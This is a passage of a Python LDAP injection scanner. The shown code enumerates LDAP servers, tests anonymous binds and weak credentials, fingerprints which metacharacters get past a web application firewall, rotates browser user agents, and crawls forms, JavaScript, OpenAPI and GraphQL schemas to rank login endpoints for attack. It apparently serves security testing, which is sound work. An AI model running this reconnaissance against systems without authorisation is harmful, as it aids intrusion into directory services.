        rootdse = self.fetch_rootdse(host, primary_port)
        intel["server_type"]  = rootdse.get("server_type", LDAPServerType.GENERIC.value)
        intel["rootdse_data"] = rootdse
        attrs = rootdse.get("attributes", {})

        # SASL Enumeration
        sasl = attrs.get("supportedSASLMechanisms", [])
        if sasl:
            intel["sasl_mechanisms"] = sasl
            verbose(f"  SASL: {sasl}")

        # Schema Fetching
        subschema = attrs.get("subschemaSubentry", [""])[0]
        if subschema:
            sock = self._connect(host, primary_port, use_tls)
            if sock:
                self._send_recv(sock, LDAPPacketBuilder.anonymous_bind(1))
                schema_pdu = LDAPPacketBuilder.schema_search(subschema, 2)
                resp = self._send_recv(sock, schema_pdu, max_recv=16384)
                sock.close()
                intel["schema_attributes"] = list(LDAPResponseParser.parse_rootdse_response(resp).keys())
                verbose(f"  Schema attributes discovered: {len(intel['schema_attributes'])}")

        # Password Policy
        if intel["server_type"] == LDAPServerType.AD.value:
            intel["password_policy"] = {"check": "AD lockout policies likely enforced"}
        elif "pwdAttribute" in attrs:
            intel["password_policy"] = {"type": "OpenLDAP ppolicy", "attr": attrs.get("pwdAttribute")}

        # Findings
        if attrs or rootdse.get("raw_response"):
            findings.append(RawLDAPFinding(
                host=host, port=primary_port, finding_type="ROOTDSE_EXPOSED",
                severity=Severity.MEDIUM, evidence=f"LDAP RootDSE exposed. Server type: {intel['server_type']}",
                server_type=intel["server_type"], rootdse_data=attrs
            ))

        # Anonymous Bind
        anon_finding = self.test_anonymous_bind(host, primary_port)
        if anon_finding:
            findings.append(anon_finding)
            intel["anonymous_bind_allowed"] = True
        self._cfg._anonymous_bind_confirmed = True  # V14: flag for TRUE probe guard

        # Weak Credentials
        cred_finding = self.test_weak_credentials(host, primary_port, intel["server_type"])
        if cred_finding: findings.append(cred_finding)

        return findings, intel

# ═══════════════════════════════════════════════════════════════════════════════
# §10  HTTP CLIENT — Dual-state session management
# ═══════════════════════════════════════════════════════════════════════════════

_USER_AGENTS = [
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
     "AppleWebKit/537.36 Chrome/124 Safari/537.36"),
    ("Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) "
     "AppleWebKit/605.1.15 Version/17.4 Safari/605.1.15"),
    ("Mozilla/5.0 (X11; Linux x86_64; rv:126.0) "
     "Gecko/20100101 Firefox/126.0"),
    ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
     "AppleWebKit/537.36 Chrome/125 Safari/537.36 Edg/125.0"),
]

_ACCEPT_LANGS = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.8,en-US;q=0.6",
    "de-DE,de;q=0.7,en;q=0.3",
]


# ═══════════════════════════════════════════════════════════════════════════════
# §10  ENTERPRISE GUARDS (Wave 4)
# ═══════════════════════════════════════════════════════════════════════════════

class CSRFTokenManager:
    """Manages multi-step CSRF token extraction and rotation (v3.0)."""
    def __init__(self):
        self._tokens: Dict[str, str] = {}
        self._lock = threading.Lock()

    def update_from_html(self, html: str):
        """Extract CSRF tokens from common HTML patterns."""
        if not html: return
        with self._lock:
            # Common hidden inputs
            for name in ["csrf", "_csrf", "authenticity_token", "csrfmiddlewaretoken", "__RequestVerificationToken"]:
                m = re.search(fr'name=["\']{name}["\'][^>]*value=["\']([^"\']+)["\']', html, re.I)
                if not m: # try value before name
                    m = re.search(fr'value=["\']([^"\']+)["\'][^>]*name=["\']{name}["\']', html, re.I)
                if m:
                    self._tokens[name] = m.group(1)
            
            # Meta tags
            m = re.search(r'meta[^>]*name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)["\']', html, re.I)
            if m: self._tokens["X-CSRF-Token"] = m.group(1)

    def get_tokens(self) -> Dict[str, str]:
        with self._lock: return dict(self._tokens)


class AdaptiveRateController:
    """Detects 429s and implements exponential backoff with jitter (v3.0)."""
    def __init__(self, base_rps: float):
        self.base_delay = 1.0 / max(0.1, base_rps)
        self.current_delay = self.base_delay
        self.backoff_factor = 2.0
        self.max_delay = 10.0
        self._lock = threading.Lock()
        self._last_request_time = 0.0

    def wait(self):
        with self._lock:
            elapsed = time.time() - self._last_request_time
            to_wait = self.current_delay - elapsed
            if to_wait > 0:
                time.sleep(to_wait)
            self._last_request_time = time.time()

    def throttle(self):
        """Called on 429: Increase delay."""
        with self._lock:
            self.current_delay = min(self.max_delay, self.current_delay * self.backoff_factor)
            warn(f"Rate limit detected (429). Backoff: {self.current_delay:.2f}s")

    def relax(self):
        """Called on success: Gradually return to base RPS."""
        with self._lock:
            if self.current_delay > self.base_delay:
                self.current_delay = max(self.base_delay, self.current_delay * 0.9)


# [removed 18 lines -- class AccountLockoutGuard superseded by core/http_client.py (re-ported this session)]


class InjectionSafetyGuard:
    """Non-destructive payload safety checks (v3.0)."""
    DANGER_KEYWORDS = ["delete", "drop", "modify", "remove", "trunc"]
    
    @classmethod
    def is_safe(cls, url: str, payload: str) -> bool:
        """Heuristic safety check."""
        # Risk: Sensitive endpoints + certain keywords
        url_lower = url.lower()
        if "password" in url_lower and "change" in url_lower:
            return False
        # Avoid known destructive patterns if we ever added them (future proofing)
        pay_lower = payload.lower()
        for k in cls.DANGER_KEYWORDS:
            if f"({k}" in pay_lower: return False
        return True


# [removed 398 lines -- class HTTPClient superseded by core/http_client.py]

# ═══════════════════════════════════════════════════════════════════════════════
# §11  PHASE 0 — TARGET INTELLIGENCE COMPONENTS
# ═══════════════════════════════════════════════════════════════════════════════

class WAFFingerprinter:
    """
    Tests which LDAP metacharacters survive WAF filtering.
    Result stored in client.survived_chars for payload selection.
    """

    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client

    def fingerprint(self) -> Set[str]:
        """
        Send each metacharacter in a probe and check if blocked.
        Returns set of characters that pass WAF filters.
        """
        survived: Set[str] = set()
        tprint(f"  {color('WAF Probe:', C.BOLD + C.BCYAN)} {color('Analyzing filters...', C.DIM)}")
        
        for ch in LDAP_METACHAR_SET:
            payload = f"probe{ch}test"
            resp    = self._client.post(
                self._cfg.target,
                data={"username": payload},
                phase="discovery",
            )
            if resp is None:
                # Assume character survives (conservative)
                survived.add(ch)
                tprint(f"    {color('passed ', C.GREEN)} {color(ch, C.BOLD)} {color('(timeout)', C.DIM)}")
                continue
                
            blocked = (
                resp.status_code in (403, 406, 429)
                or any(wp.search(resp.text or "")
                       for _, wp in WAF_SIGS)
            )
            if not blocked:
                survived.add(ch)
                tprint(f"    {color('passed ', C.GREEN)} {color(ch, C.BOLD)}")
            else:
                tprint(f"    {color('blocked', C.BRED)} {color(ch, C.BOLD)}")

        result = survived if survived else set(LDAP_METACHAR_SET)
        self._client._survived_chars = result
        info(f"WAF fingerprint: {len(result)}/{len(LDAP_METACHAR_SET)} metacharacters pass")
        return result



class NetworkJitterCalibrator:
    """
    Measures network jitter to calibrate timing detection thresholds.
    Uses 8 samples — sufficient for Welch t-test statistical power.
    Runs over a raw session to avoid counting against budget.
    """

    _SAMPLES = 8

    def __init__(self, cfg: ScanConfig):
        self._cfg = cfg

    def calibrate(self) -> Optional[float]:
        """
        Returns calibrated z_min threshold for timing anomaly detection.
        Returns None if jitter is too high (timing detection disabled).
        """
        times: List[float] = []
        # Build a raw session that bypasses budget tracking
        raw_session = requests.Session()
        raw_session.verify = self._cfg.verify_ssl
        if self._cfg.proxy:
            raw_session.proxies = {
                "http": self._cfg.proxy,
                "https": self._cfg.proxy,
            }

        try:
            for i in range(self._SAMPLES):
                try:
                    r = raw_session.get(
                        self._cfg.target,
                        timeout=min(self._cfg.timeout, 5),
                        verify=self._cfg.verify_ssl,
                        allow_redirects=True,
                    )
                    times.append(r.elapsed.total_seconds())
                except Exception:
                    pass
                time.sleep(0.05)
                # Early exit if stable
                if i >= 4 and len(times) >= 4:
                    med = statistics.median(times)
                    mad = statistics.median(
                        [abs(t - med) for t in times])
                    cv  = (1.4826 * mad) / max(med, 0.001)
                    if cv < 0.04:
                        verbose(f"  Jitter: stable after {i+1} samples")
                        break
        finally:
            raw_session.close()

        if len(times) < 4:
            return self._cfg.timing_z_min

        med     = statistics.median(times)
        mad     = statistics.median([abs(t - med) for t in times])
        jitter  = (1.4826 * mad) / max(med, 0.001)

        if jitter < 0.05:
            z_min = 2.5
        elif jitter < 0.15:
            z_min = 3.0
        elif jitter < 0.30:
            z_min = 4.0
        else:
            warn(f"  [V15-E10] High network jitter ({jitter:.2f}) — "
                 f"timing detection DISABLED for this scan.\n"
                 f"  Impact: Timing-based side-channel detection unavailable.\n"
                 f"  Primary detectors still active: error-based (95%) + blind boolean (80%).\n"
                 f"  Recommendation: Run from a low-latency direct connection (not via proxy).")
            return None

        info(f"  Jitter calibration: jitter={jitter:.3f} "
             f"→ z_min={z_min} ({len(times)} samples)")
        return z_min


class FrameworkDetector:
    """
    Detects backend framework and LDAP library from HTTP responses.
    Feeds server-specific payload selection.
    """

    _SIGS: List[Tuple[str, str, re.Pattern]] = [
        ("spring",  "header", re.compile(
            r"X-Application-Context|spring|whitelabel", re.I)),
        ("spring",  "body",   re.compile(
            r"Whitelabel Error Page|Spring Boot|"
            r"org\.springframework", re.I)),
        ("aspnet",  "header", re.compile(
            r"X-Powered-By:\s*ASP\.NET|X-AspNet-Version", re.I)),
        ("aspnet",  "body",   re.compile(
            r"__VIEWSTATE|__EVENTVALIDATION|System\.Web", re.I)),
        ("aspnet",  "cookie", re.compile(
            r"ASP\.NET_SessionId", re.I)),
        ("express", "header", re.compile(
            r"X-Powered-By:\s*Express", re.I)),
        ("django",  "header", re.compile(
            r"csrftoken|django", re.I)),
        ("django",  "body",   re.compile(
            r"Django.*Debug|Page not found.*Django", re.I)),
        ("shiro",   "cookie", re.compile(
            r"rememberMe=", re.I)),
        ("shiro",   "body",   re.compile(
            r"org\.apache\.shiro|ShiroFilter", re.I)),
        ("php",     "header", re.compile(
            r"X-Powered-By:\s*PHP", re.I)),
        ("iis",     "header", re.compile(
            r"Server:\s*Microsoft-IIS", re.I)),
    ]

    @classmethod
    def detect(cls, resp: requests.Response) -> Dict[str, Any]:
        """Detect framework from HTTP response."""
        scores: Dict[str, int] = {}
        headers_raw = "\n".join(
            f"{k}: {v}" for k, v in resp.headers.items())
        body_trunc  = (resp.text or "")[:6000]
        cookies_raw = "; ".join(
            f"{k}={v}" for k, v in resp.cookies.items())

        for fw, source, pat in cls._SIGS:
            target = {
                "header": headers_raw,
                "body":   body_trunc,
                "cookie": cookies_raw,
            }.get(source, "")
            if pat.search(target):
                scores[fw] = scores.get(fw, 0) + 1

        if not scores:
            return {
                "framework":  "generic",
                "confidence": 0,
            }
        top = max(scores, key=lambda k: scores[k])
        return {
            "framework":  top,
            "confidence": min(scores[top] * 30, 100),
            "all_scores": scores,
        }

# ═══════════════════════════════════════════════════════════════════════════════
# §12  PHASE 1 — DISCOVERY ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

class EndpointRiskRanker:
    """
    Scores and ranks endpoints by LDAP injection probability.
    Higher score = scan first.
    """

    _METHOD_SCORE = {
        "POST":   10,
        "PUT":    8,
        "PATCH":  7,
        "DELETE": 6,
        "GET":    5,
    }

    _PARAM_HIGH = frozenset([
        "username", "user", "uid", "login", "email", "mail",
        "cn", "dn", "search", "query", "filter", "ldap_filter",
        "q", "principal", "samaccountname", "userprincipalname",
        "binddn", "base", "basedn", "objectclass", "account", "id",
    ])

    @classmethod
    def score_param(cls, name: str) -> int:
        nl = name.lower()
        if nl in cls._PARAM_HIGH:
            return 4
        for kw in ("user", "login", "email", "uid", "pass",
                   "auth", "search", "query", "filter", "account",
                   "name", "dn", "cn", "ldap"):
            if kw in nl:
                return 2
        return 1

    @classmethod
    def rank(cls, eps: List[Endpoint],
             ldap_ports_open: bool = False,
             framework: str = "generic") -> List[Endpoint]:
        """Score all endpoints and return sorted list."""

        def _score(ep: Endpoint) -> float:
            ldap_sc  = ep.ldap_prob * 0.40
            param_sc = sum(
                cls.score_param(p) for p in ep.params[:4]
            ) * 0.20
            auth_bon = 20.0 if ep.is_auth_ep else 0.0
            meth_sc  = cls._METHOD_SCORE.get(
                ep.method.upper(), 5) * 0.10 * 10
            # Boost if LDAP port confirmed on same host
            net_bon  = 15.0 if ldap_ports_open else 0.0
            # Wave 3: Framework + Endpoint type boost (§4.1)
            fw_bon   = 10.0 if framework in ("spring", "aspnet", "shiro") else 0.0
            api_bon  = 12.0 if "/api/" in ep.url.lower() else 0.0
            json_bon = 8.0 if ep.use_json else 0.0
            
            return (ldap_sc + param_sc + auth_bon
                    + meth_sc + net_bon + fw_bon + api_bon + json_bon)

        for ep in eps:
            ep.priority = _score(ep)
        return sorted(eps, key=lambda e: -e.priority)


class StaticCrawler:
    """
    Crawls target for form-based endpoints.
    Produces both unauth and auth endpoint variants.
    """

    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client
        self._target = cfg.target.rstrip("/")
        self._seen:  Set[str] = set()
        self._page_html_cache: Dict[str, str] = {}   # V8: URL → HTML snippet

    def _normalise(self, url: str) -> Optional[str]:
        try:
            parsed = urlparse(urljoin(self._target, url))
            if parsed.scheme not in ("http", "https"):
                return None
            tgt = urlparse(self._target)
            if parsed.netloc.lower() != tgt.netloc.lower():
                return None
            path = parsed.path.rstrip("/") or "/"
            if STATIC_EXT_RE.search(path):
                return None
            return urlunparse((
                parsed.scheme,
                parsed.netloc.lower(),
                path, "", "", ""
            ))
        except Exception:
            return None

    def _extract_links(self, base: str,
                       html: str) -> List[str]:
        links: List[str] = []
        if _BS4_OK:
            try:
                soup = BeautifulSoup(html, "html.parser")
                for tag in soup.find_all(["a", "form", "link"]):
                    href = tag.get("href") or tag.get("action")
                    if href:
                        n = self._normalise(urljoin(base, href))
                        if n:
                            links.append(n)
            except Exception:
                pass
        # Regex fallback
        for m in re.finditer(
            r'(?:href|action)=["\']([^"\']+)["\']', html, re.I
        ):
            n = self._normalise(urljoin(base, m.group(1)))
            if n:
                links.append(n)
        return links

    def _extract_forms(self, base: str,
                       html: str) -> List[Endpoint]:
        """Extract form-based endpoints."""
        eps: List[Endpoint] = []
        if _BS4_OK:
            eps = self._extract_forms_bs4(base, html)
        if not eps:
            eps = self._extract_forms_regex(base, html)
        return eps

    def _extract_forms_bs4(self, base: str,
                            html: str) -> List[Endpoint]:
        eps: List[Endpoint] = []
        try:
            soup = BeautifulSoup(html, "html.parser")
            for form in soup.find_all("form"):
                action = form.get("action", "")
                method = form.get("method", "GET").upper()
                url    = (self._normalise(
                    urljoin(base, action)) or base)
                params = [
                    i.get("name", "").strip()
                    for i in form.find_all(
                        ["input", "select", "textarea"])
                    if i.get("name")
                ]
                params = [p for p in params if p]
                if not params:
                    continue
                is_auth = bool(
                    AUTH_EP_RE.search(urlparse(url).path)
                    or any(p.lower() in (
                        "password", "pass", "pwd", "pin")
                        for p in params)
                    # V7 FIX: Also detect forms with user+password param combo
                    # regardless of URL path (catches /account/verify, /user/check etc.)
                    or (
                        any(p.lower() in ("user","uid","username","login","email","mail","principal")
                            for p in params)
                        and any(p.lower() in ("password","pass","pwd","pin","secret","credential")
                                for p in params)
                    )
                )
                csrf: Dict[str, str] = {}
                for inp in form.find_all(
                    "input", {"type": "hidden"}
                ):
                    n, v = inp.get("name",""), inp.get("value","")
                    if n and re.search(
                        r"csrf|token|nonce", n, re.I
                    ):
                        csrf[n] = v
                # Determine default param values from form
                defaults: Dict[str, str] = {}
                for inp in form.find_all(["input","select"]):
                    n = inp.get("name","")
                    if n:
                        defaults[n] = inp.get("value","") or ""
                ep = Endpoint(
                    url=url,
                    method=method,
                    params=params,
                    source="form",
                    auth_state=AuthState.UNAUTH,
                    is_auth_ep=is_auth,
                    ldap_prob=35 if is_auth else 15,
                    use_json=False,
                    csrf_data=csrf,
                    default_params=defaults,
                    discovered_via=base,
                )
                eps.append(ep)
        except Exception:
            pass
        return eps

    def _extract_forms_regex(self, base: str,
                              html: str) -> List[Endpoint]:
        """Pure-regex form extraction fallback."""
        eps: List[Endpoint] = []
        form_re  = re.compile(
            r'<form([^>]*)>(.*?)</form>',
            re.DOTALL | re.I
        )
        input_re = re.compile(
            r'<(?:input|select|textarea)[^>]*'
            r'\bname\s*=\s*["\']([^"\']+)["\']',
            re.I
        )
        for fm in form_re.finditer(html):
            attrs     = fm.group(1)
            body      = fm.group(2)
            action_m  = re.search(
                r'action\s*=\s*["\']([^"\']*)["\']',
                attrs, re.I
            )
            method_m  = re.search(
                r'method\s*=\s*["\']([^"\']*)["\']',
                attrs, re.I
            )
            action = action_m.group(1) if action_m else ""
            method = (method_m.group(1).upper()
                      if method_m else "POST")
            if method not in (
                "GET","POST","PUT","PATCH","DELETE"
            ):
                method = "POST"
            params = [
                p.strip() for p in input_re.findall(body)
                if p.strip()
            ]
            if not params:
                continue
            url     = self._normalise(
                urljoin(base, action)) or base
            is_auth = bool(
                AUTH_EP_RE.search(urlparse(url).path)
                or any(p.lower() in (
                    "password","pass","pwd","pin")
                    for p in params)
            )
            eps.append(Endpoint(
                url=url, method=method, params=params,
                source="form_regex",
                auth_state=AuthState.UNAUTH,
                is_auth_ep=is_auth,
                ldap_prob=35 if is_auth else 15,
                discovered_via=base,
            ))
        return eps

    def _ldap_prob_from_response(self, url: str,
                                  body: str,
                                  headers: dict) -> int:
        """Score LDAP probability from page content."""
        score = 0
        path  = urlparse(url).path.lower()
        if any(kw in path for kw in (
            "/ldap","/directory","/ad/",
            "/activedirectory","/bind",
            "/sso","/login","/auth"
        )):
            score += 20
        if LDAP_ERRORS_RE.search(body):
            score += 50
        if re.search(
            r"ldap|active.?directory|openldap|"
            r"javax\.naming|NamingException|"
            r"cn=|dc=|ou=|objectClass|sAMAccountName",
            body + " ".join(
                f"{k}:{v}" for k, v in headers.items()
            ), re.I
        ):
            score += 25
        return min(score, 80)

    def crawl(self) -> Tuple[List[str], List[Endpoint]]:
        """
        Crawl target. Returns (pages_visited, endpoints_found).
        ENHANCEMENT #2: Updated for higher page limits and configurable crawl depth.
        """
        queue      = [self._target]
        self._seen = {self._target}
        pages:     List[str]      = []
        endpoints: List[Endpoint] = []
        depth_map: Dict[str, int] = {self._target: 0}

        # ENHANCEMENT #2: Use configurable page limit (was hardcoded to 60)
        page_limit = self._cfg.crawl_page_limit

        while queue and len(pages) < page_limit:
            url   = queue.pop(0)
            depth = depth_map.get(url, 0)
            if depth > self._cfg.depth:
                continue
            resp = self._client.get(
                url, phase="discovery")
            if resp is None:
                continue
            ct = resp.headers.get("Content-Type", "")
            if ("text/html" not in ct
                    and "application/json" not in ct):
                continue
            html  = resp.text or ""
            pages.append(url)
            # Extract LDAP probability from this page
            page_prob = self._ldap_prob_from_response(
                url, html, dict(resp.headers))
            # Extract endpoints
            for ep in self._extract_forms(url, html):
                ep.ldap_prob = max(ep.ldap_prob, page_prob)
                endpoints.append(ep)
            # V8: Cache HTML content for WebSocket probe
            self._page_html_cache[url] = html[:8000]
            # Queue links
            for link in self._extract_links(url, html):
                if link and link not in self._seen:
                    self._seen.add(link)
                    depth_map[link] = depth + 1
                    queue.append(link)

        info(f"  Crawl: {len(pages)} pages, "
             f"{len(endpoints)} form endpoints")

        # Fallback if nothing found
        if not endpoints:
            warn("  Crawl: 0 endpoints — activating fallback")
            endpoints = self._fallback_endpoints()

        return pages, endpoints

    def _fallback_endpoints(self) -> List[Endpoint]:
        """
        Minimal fallback when crawl finds nothing.
        Only 3 synthetic endpoints — POST, GET, API login.
        """
        parsed = urlparse(self._target)
        base   = urlunparse(parsed._replace(
            query="", fragment=""))
        eps: List[Endpoint] = [
            Endpoint(
                url=base, method="POST",
                params=["username","password","email","login","uid","mail","id","user"],
                source="fallback",
                is_auth_ep=True,
                ldap_prob=40,
                discovered_via=self._target,
            ),
            Endpoint(
                url=base, method="GET",
                params=["search","q","query","filter","cn","name","member","group","ou"],
                source="fallback",
                is_auth_ep=False,
                ldap_prob=25,
                discovered_via=self._target,
            ),
        ]
        # Probe /api/login
        api_login = urljoin(
            f"{parsed.scheme}://{parsed.netloc}", "/api/login")
        try:
            r = self._client.get(api_login, phase="discovery")
            if r and r.status_code not in (404, 410):
                eps.append(Endpoint(
                    url=api_login, method="POST",
                    params=["username","password"],
                    source="fallback",
                    is_auth_ep=True,
                    ldap_prob=45,
                    use_json=True,
                    discovered_via=self._target,
                ))
        except Exception:
            pass
        return eps


class SPAHarvester:
    """
    Advanced API harvester for SPAs.
    Features:
      - Iterative parameter probing (Discovery via Error parsing)
      - JS endpoint extraction
      - Obfuscated slug scanning
    """

    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client
        self._target = cfg.target.rstrip("/")

    def _normalise(self, path: str) -> Optional[str]:
        try:
            full   = urljoin(self._target, path)
            parsed = urlparse(full)
            if STATIC_EXT_RE.search(parsed.path):
                return None
            return urlunparse((
                parsed.scheme,
                parsed.netloc.lower(),
                parsed.path.rstrip("/") or "/",
                "","",""
            ))
        except Exception:
            return None

    def _probe_params(self, url: str) -> List[str]:
        """Iterative parameter discovery via error parsing (SPA behavior)."""
        discovered = []
        # Common LDAP/Auth keywords to seed the probe
        seeds = ["username", "user", "query", "search", "filter"]
        
        # Initial attempt with no params to trigger "missing param" error
        for _ in range(4):
            data = {p: "val" for p in discovered}
            resp = self._client.post(url, json_body=data, phase="discovery")
            if not resp: break
            
            body = resp.text or ""
            # Match patterns like: "Missing parameter 'username'", "field 'id' is required"
            m = re.search(r"(?:missing|required|expecting|provide)\s+(?:parameter|field|key|argument)\s+['\"]?([a-zA-Z0-9_\-]+)['\"]?", body, re.I)
            if m:
                p = m.group(1)
                if p not in discovered:
                    discovered.append(p)
                    continue
            break
            
        if not discovered:
            return ["search", "query", "q", "username", "filter"]
        return list(set(discovered + seeds[:2]))

    def harvest(self, pages: List[str]) -> List[Endpoint]:
        if not self._cfg.js_crawl:
            return []
        eps:      List[Endpoint] = []
        seen_url: Set[str]       = set()

        for page in pages[:15]:
            resp = self._client.get(page, phase="discovery")
            if resp is None:
                continue
            js_urls = re.findall(
                r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']',
                resp.text, re.I
            )
            for js_path in js_urls[:6]:
                js_url  = urljoin(page, js_path)
                js_resp = self._client.get(
                    js_url, phase="discovery")
                if js_resp is None:
                    continue
                js_text = js_resp.text
                paths: Set[str] = set()
                for pat in (JS_FETCH_RE, JS_API_PATH_RE):
                    for m in pat.finditer(js_text):
                        n = self._normalise(m.group(1))
                        if n:
                            paths.add(n)
                
                # Obfuscated slug scanning (UUIDs/Hashes)
                slug_m = re.findall(r'/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}|/[0-9a-f]{32}', js_text)
                for slug in slug_m:
                    n = self._normalise(slug)
                    if n: paths.add(n)

                for api_url in paths:
                    if api_url in seen_url:
                        continue
                    seen_url.add(api_url)
                    
                    is_auth = any(kw in api_url.lower() for kw in ("auth","login","user","bind","session"))
                    
                    # Perform iterative probing on high-value endpoints
                    params = self._probe_params(api_url) if is_auth else ["search","query","q","username","filter"]
                    
                    eps.append(Endpoint(
                        url=api_url, method="POST" if is_auth else "GET",
                        params=params,
                        source="js_harvested",
                        ldap_prob=45 if is_auth else 15,
                        use_json=True,
                        is_auth_ep=is_auth,
                        discovered_via=js_url,
                    ))

        if eps:
            info(f"  SPA harvest: {len(eps)} API endpoints (probed={sum(1 for e in eps if e.is_auth_ep)})")
        return eps


class APISpecHarvester:
    """Harvests endpoints from OpenAPI/Swagger/WADL specs."""

    _SPEC_PATHS = [
        "/swagger.json", "/swagger.yaml",
        "/openapi.json", "/openapi.yaml",
        "/api-docs", "/v2/api-docs", "/v3/api-docs",
        "/api/swagger.json",
    ]

    _LDAP_PARAM_RE = re.compile(
        r"uid|username|login|cn|dn|ldap|directory|"
        r"search|filter|sAMAccountName|email|"
        r"principal|credential|account",
        re.I,
    )

    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client

    def harvest(self) -> List[Endpoint]:
        if not self._cfg.apispec_harvest:
            return []
        for path in self._SPEC_PATHS:
            url  = urljoin(self._cfg.target, path)
            resp = self._client.get(url, phase="discovery")
            if resp and resp.status_code == 200:
                try:
                    spec = json.loads(resp.text)
                    eps  = self._parse_openapi(spec)
                    if eps:
                        info(f"  APISpec: {len(eps)} endpoints "
                             f"from {path}")
                        return eps
                except Exception:
                    pass
        return []

    def _parse_openapi(self, spec: Dict) -> List[Endpoint]:
        eps: List[Endpoint] = []
        servers = spec.get("servers", [])
        base    = (servers[0].get("url", self._cfg.target)
                   if servers else self._cfg.target)
        for path, methods in spec.get("paths", {}).items():
            for method, op in methods.items():
                if method.upper() not in (
                    "GET","POST","PUT","PATCH","DELETE"
                ):
                    continue
                params: List[str] = []
                for p in (op.get("parameters") or []):
                    name = p.get("name","")
                    if name and self._LDAP_PARAM_RE.search(name):
                        params.append(name)
                if not params:
                    params = ["q","search","username","filter"]
                full_url = urljoin(base, path)
                eps.append(Endpoint(
                    url=full_url,
                    method=method.upper(),
                    params=list(dict.fromkeys(params)),
                    source="openapi_spec",
                    ldap_prob=20,
                    discovered_via=path,
                ))
        return eps


class GraphQLHarvester:
    """
    ENHANCEMENT #9: GraphQL introspection and mutation discovery.
    Queries GraphQL endpoints for schema and extracts mutation fields with string arguments.
    These are LDAP injection candidates in GraphQL-backed LDAP APIs.
    """

    _GRAPHQL_PATHS = [
        "/graphql",
        "/api/graphql",
        "/query",
        "/graphql/query",
        "/api/v1/graphql",
        "/api/v2/graphql",
        "/graph",
        "/gql",
    ]

    # GraphQL introspection query — V7: introspects both queryType and mutationType
    _INTROSPECTION_QUERY = """
    query IntrospectionQuery {
      __schema {
        queryType {
          fields {
            name
            args {
              name
              type {
                kind
                name
                ofType {
                  kind
                  name
                }
              }
            }
          }
        }
        mutationType {
          fields {
            name
            args {
              name
              type {
                kind
                name
                ofType {
                  kind
                  name
                }
              }
            }
          }
        }
      }
    }
    """

    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client

    def harvest(self) -> List[Endpoint]:
        """Try to harvest GraphQL mutations from available endpoints."""
        for path in self._GRAPHQL_PATHS:
            url  = urljoin(self._cfg.target, path)
            eps  = self._try_introspect(url)
            if eps:
                info(f"  GraphQL: {len(eps)} mutation endpoints from {path}")
                return eps
        return []

    def _try_introspect(self, url: str) -> List[Endpoint]:
        """Send introspection query and parse mutations."""
        try:
            payload = {"query": self._INTROSPECTION_QUERY}
            resp = self._client.post(url, json_body=payload, phase="discovery")

            if not resp or resp.status_code != 200:
                return []

            data = json.loads(resp.text)
            schema = data.get("data", {}).get("__schema", {})
            eps: List[Endpoint] = []

            # V7 FIX: Process both mutations AND queries (many LDAP-backed GQL
            # APIs expose auth via query { login(...) } not mutations)
            for op_type, is_mutation in [("mutationType", True), ("queryType", False)]:
                op_schema = schema.get(op_type, {})
                if not op_schema:
                    continue
                fields = op_schema.get("fields", [])

                for field in fields:
                    field_name = field.get("name", "")
                    args = field.get("args", [])

                    # Auth-related field detection
                    is_auth_field = any(kw in field_name.lower()
                                        for kw in ("login","auth","sign","bind","token","session","user"))

                    string_args = [
                        arg.get("name", "")
                        for arg in args
                        if self._is_string_type(arg.get("type", {}))
                        and arg.get("name", "")
                    ]

                    if string_args:
                        src = "graphql_mutation" if is_mutation else "graphql_query"
                        eps.append(Endpoint(
                            url=url,
                            method="POST",
                            params=string_args,
                            source=src,
                            ldap_prob=45 if is_auth_field else 25,
                            use_json=True,
                            is_auth_ep=is_auth_field,
                            discovered_via=f"{op_type}:{field_name}",
                            context_type="graphql",
                        ))

            return eps

        except Exception:
            return []

    def _is_string_type(self, type_obj: Dict) -> bool:
        """Check if type is or wraps String type."""
        if not isinstance(type_obj, dict):
            return False
        
        # Direct String type
        if type_obj.get("name") == "String":
            return True
        
        # Wrapped in NonNull
        if type_obj.get("kind") == "NON_NULL":
            return self._is_string_type(type_obj.get("ofType", {}))
        
        # Wrapped in List
        if type_obj.get("kind") == "LIST":
            return self._is_string_type(type_obj.get("ofType", {}))
        
        return False


class DiscoveryFileHarvester:
    """
    Passive endpoint discovery via structural files.
    Targets robots.txt, sitemap.xml, security.txt, and .env leaks.
    """

    _PATHS = [
        "/sitemap.xml", "/sitemap_index.xml",
        "/robots.txt", "/security.txt", "/.well-known/security.txt"
    ]

    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client

    def harvest(self) -> List[str]:
        if not self._cfg.sitemap_harvest:
            return []
        
        target_netloc = urlparse(self._cfg.target).netloc.lower()
        urls: List[str] = []
        
        for path in self._PATHS:
            full = urljoin(self._cfg.target, path)
            resp = self._client.get(full, phase="discovery")
            if resp is None or resp.status_code != 200:
                continue
            text = resp.text or ""
            
            if "sitemap" in path:
                for m in re.finditer(r"<loc>\s*(https?://[^\s<]+)\s*</loc>", text, re.I):
                    urls.append(m.group(1).strip())
            elif "robots" in path:
                for line in text.splitlines():
                    if line.lower().startswith(("allow:","disallow:")):
                        parts = line.split(":", 1)
                        if len(parts) == 2:
                            p = parts[1].strip()
                            if p and p != "/" and "*" not in p:
                                urls.append(urljoin(self._cfg.target, p))
            elif "security" in path:
                # Extract any Contact: or hire-me: links as potential endpoints
                # Fix 3: Added domain filter to prevent external injections via security.txt
                for m in re.finditer(r"https?://[^\s]+", text):
                    raw_url = m.group(0).rstrip(".,;)")
                    if urlparse(raw_url).netloc.lower() == target_netloc:
                        urls.append(raw_url)
                    else:
                        verbose(f"  Security.txt: skipping external URL {raw_url}")
                    
        return list(dict.fromkeys(urls))


class EndpointNormalizer:
    """Deduplicates endpoints by (method, path, content-type, auth_state)."""

    @staticmethod
